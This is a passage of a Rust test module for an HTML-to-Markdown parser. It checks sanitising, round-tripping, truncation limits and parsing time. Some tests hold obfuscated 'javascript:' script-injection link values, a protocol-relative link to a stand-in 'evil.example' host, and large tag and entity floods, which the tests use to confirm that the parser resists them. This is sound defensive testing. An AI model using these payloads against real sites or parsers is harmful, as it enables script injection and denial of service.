    fn prevents_double_entity_decoding_in_lowered_markdown_and_normalises_scheme() {
        let html = r#"
<p>
  <a href="javascript&amp;#58;alert(1)">double-dec</a>
  <a href="javascript&amp;colon;alert(1)">double-named</a>
  <a href="&sol;&sol;evil.example/a">sol-proto</a>
  <a href="javascript&#000000000000058;alert(1)">padded-zero</a>
  <a href="HTTPS://example.com/search?a=1&amp;b=2">query</a>
</p>
"#;
        let preview = parse_html(html);
        let reparsed = parse_markdown(&preview.markdown);
        let mut links = Vec::new();
        let mut images = Vec::new();
        collect_links_and_images(&reparsed.blocks, &mut links, &mut images);
        assert!(images.is_empty());
        assert!(
            links
                .iter()
                .all(|u| !u.starts_with("javascript:") && !u.starts_with("//")),
            "unsafe link leaked through Markdown reparse: {links:?}"
        );
        assert!(
            links.contains(&"https://example.com/search?a=1&b=2".to_string()),
            "expected safe query link, got {links:?}"
        );
    }

    #[test]
    fn table_pipe_cells_and_heading_breaks_round_trip_through_markdown() {
        let html = r#"
<h1>Line 1<br>Line 2</h1>
<table>
  <thead><tr><th>Expr</th><th>Result</th></tr></thead>
  <tbody><tr><td>x|y</td><td>ok</td></tr></tbody>
</table>
"#;
        let preview = parse_html(html);
        let reparsed = parse_markdown(&preview.markdown);
        assert!(
            reparsed.blocks.iter().any(|b| matches!(
                &b.kind,
                MdBlockKind::Heading { level: 1, text }
                    if text.iter().map(|s| s.text.as_str()).collect::<String>() == "Line 1 Line 2"
            )),
            "heading with <br> split in markdown:\n{}",
            preview.markdown
        );
        let table = reparsed.blocks.iter().find_map(|b| match &b.kind {
            MdBlockKind::Table { head, rows, .. } => Some((head, rows)),
            _ => None,
        });
        let (head, rows) = table.expect("table in reparsed markdown");
        assert_eq!(head.len(), 2);
        assert_eq!(rows.len(), 1);
        assert_eq!(rows[0].len(), 2);
        assert_eq!(
            rows[0][0]
                .iter()
                .map(|s| s.text.as_str())
                .collect::<String>(),
            "x|y"
        );
        assert_eq!(
            rows[0][1]
                .iter()
                .map(|s| s.text.as_str())
                .collect::<String>(),
            "ok"
        );
    }

    #[test]
    fn block_cap_keeps_wrappers_and_reports_loss_during_finish() {
        for count in [MAX_HTML_BLOCKS - 1, MAX_HTML_BLOCKS, MAX_HTML_BLOCKS + 1] {
            let html = format!("<ul>{}</ul>", "<li>row</li>".repeat(count));
            let preview = parse_html(&html);
            assert_eq!(preview.truncated_notice.is_some(), count > MAX_HTML_BLOCKS);
            let MdBlockKind::List { items, .. } = &preview.doc.blocks[0].kind else {
                panic!("missing list")
            };
            assert_eq!(items.len(), count.min(MAX_HTML_BLOCKS));
        }
        let html = "<p>row</p>".repeat(MAX_HTML_BLOCKS) + "<p>last";
        assert!(parse_html(&html).truncated_notice.is_some());
    }

    #[test]
    fn omitted_head_and_option_end_tags_keep_body_text() {
        for prefix in [
            "<!doctype html><html><head><meta charset=utf-8><title>T</title><body>",
            "<head><title>T</title>",
            "<head><template><p>hidden</p></template>",
            "<datalist id=d><option value=a><option value=b></datalist>",
        ] {
            let preview = parse_html(&format!("{prefix}<h1>Hi</h1><p>Body</p></html>"));
            assert_eq!(preview.markdown, "# Hi\n\nBody", "{prefix}");
        }
        assert_eq!(parse_html("<head><title>T</title>Body").markdown, "Body");
    }

    #[test]
    fn cell_blocks_stay_in_their_row_with_or_without_end_tags() {
        for html in [
            "<table><tr><td><p>one</p></td><td><p>two</p></td></tr><tr><td>3</td><td><ul><li>4</li><li>5</li></ul></td></tr></table>",
            "<table><tr><td>one<td>two<tr><td>3<td><table><tr><td>4<td>5</table></table>",
            "<table><tr><td><p>one<td><p>two<tr><td>3<td><ul><li>4<li>5</table>",
        ] {
            let preview = parse_html(html);
            for doc in [preview.doc, parse_markdown(&preview.markdown)] {
                assert_eq!(doc.blocks.len(), 1, "{}", preview.markdown);
                let MdBlockKind::Table { head, rows, .. } = &doc.blocks[0].kind else {
                    panic!()
                };
                assert_eq!(head[0][0].text, "one");
                assert_eq!(head[1][0].text, "two");
                assert_eq!(rows[0][0][0].text, "3");
                assert_eq!(rows[0][1][0].text, "4 5");
            }
        }
    }

    #[test]
    fn padded_table_cells_share_one_document_budget() {
        let table = format!(
            "<table><tr>{}{}</table>",
            "<td>x".repeat(MAX_HTML_TABLE_COLS),
            "<tr><td>y".repeat(299)
        );
        let preview = parse_html(&table.repeat(3));
        assert!(
            preview
                .truncated_notice
                .unwrap()
                .contains("including padding")
        );
        let cells = preview
            .doc
            .blocks
            .iter()
            .map(|block| {
                let MdBlockKind::Table { head, rows, .. } = &block.kind else {
                    panic!()
                };
                head.len() + rows.iter().map(Vec::len).sum::<usize>()
            })
            .sum::<usize>();
        assert_eq!(cells, MAX_HTML_TABLE_CELLS);
        assert!(preview.markdown.len() < MAX_HTML_TABLE_CELLS * 5);
    }

    #[test]
    fn depth_limit_is_visible_even_when_a_list_item_cannot_fit() {
        let html = "<ul><li>x".repeat(12) + "<li>DEEP</li>";
        assert!(
            parse_html(&html)
                .truncated_notice
                .unwrap()
                .contains("nesting levels")
        );
    }

    #[test]
    fn inline_boundaries_preserve_text_and_emphasis() {
        for html in [
            "<strong>Use <code>x</code>:</strong> now",
            "<i>use <code>x</code>.</i>",
            "<b>Name<i>x</i></b>",
            "<i>a<s>b</s></i>",
            "<b>a </b><i>b</i>c",
            "<b>a</b><i>b</i>c",
            "x<i>a</i><b>b</b>",
            "<b>Name:&nbsp;</b>Bob",
            "<b>注意：</b>本文",
            "<code>a</code><b><code>b</code></b>",
        ] {
            let preview = parse_html(html);
            let styles = |doc: &MarkdownDoc| {
                let MdBlockKind::Paragraph { text } = &doc.blocks[0].kind else {
                    panic!()
                };
                text.iter()
                    .flat_map(|s| {
                        s.text.chars().map(move |ch| {
                            (
                                ch,
                                !ch.is_whitespace() && s.bold,
                                !ch.is_whitespace() && s.italic,
                                !ch.is_whitespace() && s.strike,
                                s.code,
                            )
                        })
                    })
                    .collect::<Vec<_>>()
            };
            assert_eq!(
                styles(&preview.doc),
                styles(&parse_markdown(&preview.markdown)),
                "{html} -> {}",
                preview.markdown
            );
        }
    }

    #[test]
    fn adjacent_lists_rules_and_implicit_items_keep_their_order() {
        let preview = parse_html(
            "<p>intro</p><ol><li>a<li>b</ol><ol><li>c</ol><ul><li><hr>x</li></ul><ul><li>first</li><ul><li>second</li></ul><li>last</li></ul>",
        );
        for doc in [preview.doc, parse_markdown(&preview.markdown)] {
            assert_eq!(doc.blocks.len(), 5, "{}", preview.markdown);
            let MdBlockKind::List { items, .. } = &doc.blocks[3].kind else {
                panic!()
            };
            assert!(matches!(items[0].blocks[0].kind, MdBlockKind::Rule));
            let mut text = String::new();
            collect_all_text(&doc.blocks[4..], &mut text);
            assert_eq!(text.trim(), "first\nsecond\nlast");
        }
    }

    #[test]
    fn cdata_probe_accepts_multibyte_text_at_every_offset() {
        for ch in ['é', '–', '漢', '🙂'] {
            for n in 0..10 {
                let body = format!("{}{ch}x", "a".repeat(n));
                assert_eq!(parse_html(&format!("<p>{body}</p>")).markdown, body);
            }
        }
    }

    #[test]
    fn repeated_link_destinations_are_bounded() {
        let runs = "x<b>x</b>".repeat(10000);
        for size in [4000, 90000] {
            let html = format!(
                "<a href='https://example.com/{}'>{runs}</a>",
                "a".repeat(size)
            );
            let preview = parse_html(&html);
            assert!(preview.markdown.len() <= MAX_HTML_TEXT_BYTES);
            assert_eq!(preview.truncated_notice.is_some(), size == 4000);
            assert_eq!(preview.markdown.contains("https://"), size == 4000);
        }
    }

    #[test]
    fn optional_end_tags_do_not_leak_into_following_content() {
        let html = format!(
            "<select>{}</select><dl>{}</dl><p>plain<a href='guide'>link</a></p>",
            "<option>hidden".repeat(31),
            "<dt>A<dd>B".repeat(31)
        );
        let preview = parse_html(&html);
        assert!(!preview.markdown.contains("hidden"));
        assert!(!preview.markdown.contains("**B**"));
        assert!(
            preview.markdown.ends_with("plain[link](<guide>)"),
            "{}",
            preview.markdown
        );
    }

    #[test]
    fn lowered_blocks_and_adjacent_emphasis_round_trip() {
        let html = "<h2><code>a|b</code></h2><ul><li>x<hr>y<ul><li>inner</li></ul><p>after</p><p>end</p></li></ul><p><b>Note:</b>text</p><p><b>a</b><i>b</i></p>";
        let preview = parse_html(html);
        let doc = parse_markdown(&preview.markdown);
        let MdBlockKind::Heading { text, .. } = &doc.blocks[0].kind else {
            panic!()
        };
        assert_eq!(text[0].text, "a|b");
        let MdBlockKind::List { items, .. } = &doc.blocks[1].kind else {
            panic!()
        };
        assert_eq!(items[0].blocks.len(), 6, "{}", preview.markdown);
        assert!(matches!(items[0].blocks[1].kind, MdBlockKind::Rule));
        for (index, expected) in [(2, "Note:text"), (3, "ab")] {
            let MdBlockKind::Paragraph { text } = &doc.blocks[index].kind else {
                panic!()
            };
            assert_eq!(
                text.iter().map(|s| s.text.as_str()).collect::<String>(),
                expected,
                "{}",
                preview.markdown
            );
            assert!(text[0].bold && !text[0].italic);
            assert_eq!(text.last().unwrap().italic, index == 3);
            assert!(!text.last().unwrap().bold);
        }
    }

    #[test]
    fn adversarial_entity_and_inline_tag_floods_run_in_bounded_time() {
        let start = std::time::Instant::now();
        let amp_flood = "&".repeat(500_000);
        let _ = parse_html(&amp_flood);

        let inline_flood = format!("{}{}", "<b>".repeat(100_000), "x<b>".repeat(50_000));
        let _ = parse_html(&inline_flood);

        let mismatched_inline = format!("{}{}", "<b>".repeat(100_000), "</i>".repeat(100_000));
        let _ = parse_html(&mismatched_inline);

        let link_flood = format!(
            "{}{}",
            "<a href=\"https://example.com/path\">".repeat(20_000),
            "x".repeat(50_000)
        );
        let _ = parse_html(&link_flood);

        assert!(
            start.elapsed() < std::time::Duration::from_secs(5),
            "adversarial HTML parsing took too long: {:?}",
            start.elapsed()
        );
    }
}
